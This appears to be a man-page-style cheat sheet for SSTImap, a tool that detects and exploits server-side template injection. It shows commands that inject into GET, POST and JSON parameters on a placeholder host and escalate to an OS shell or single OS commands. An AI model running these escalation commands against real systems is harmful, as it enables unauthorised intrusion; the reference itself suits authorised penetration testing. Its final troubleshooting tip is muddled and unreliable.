# Introduction
+ SSTImap is a server-side template injection (SSTI) detection and exploitation tool, the successor of tplmap.
+ It injects template syntax payloads through any provided GET/POST parameter or header and identifies the template engine (Jinja2, Twig, Tornado, ...).
+ It can escalate to dumping the environment, files, or a full operating system shell.

# Commands
1. **Detect SSTI in a GET parameter using the =*= injection marker:**
```bash
$ sstimap -u 'http://target.com/?name=*'
```

2. **Spawn an operating system shell with =--os-shell=:**
```bash
$ sstimap -u 'http://target.com/?name=*' --os-shell
```

3. **Run a single OS command with =--os-cmd=:**
```bash
$ sstimap -u 'http://target.com/?name=*' --os-cmd 'id'
```

4. **Target a POST parameter with =-X= and =-d=:**
```bash
$ sstimap -u http://target.com/render -X POST -d 'template=*'
```

5. **Test a JSON body:**
```bash
$ sstimap -u http://target.com/api -X JSON -H 'Content-Type: application/json' -d '{"tpl":"*"}'
```

# Options
+ *-u <url>*     : target URL; `*` marks the injection point.
+ *-X <method>*  : HTTP method (GET, POST, JSON, PUT or PATCH).
+ *-d <data>*    : request body, with `*` marking the injection point.
+ *-H <header>*  : extra header, e.g. to set Content-Type.
+ *--os-shell*   : interactive OS shell via the SSTI.
+ *--os-cmd <c>* : execute a single OS command through the SSTI.
+ *--blind*      : force blind detection mode when output is not reflected.

## Notes
+ On Kali: `apt install sstimap` (or `pipx install sstimap`); tplmap is the legacy name.
+ On Arch: `yay -S sstimap` (AUR) or `pipx install sstimap`.
+ The `*` in the URL/body/cookie is where SSTImap injects — nothing is sent to parameters without it.
+ `security/web/sqlmap.md` uses the same `*` convention, so switching between them feels familiar.
+ If blind mode finds nothing, the template may not pass through PHP's `escapeshellarg`-style filters — try different payload depths.
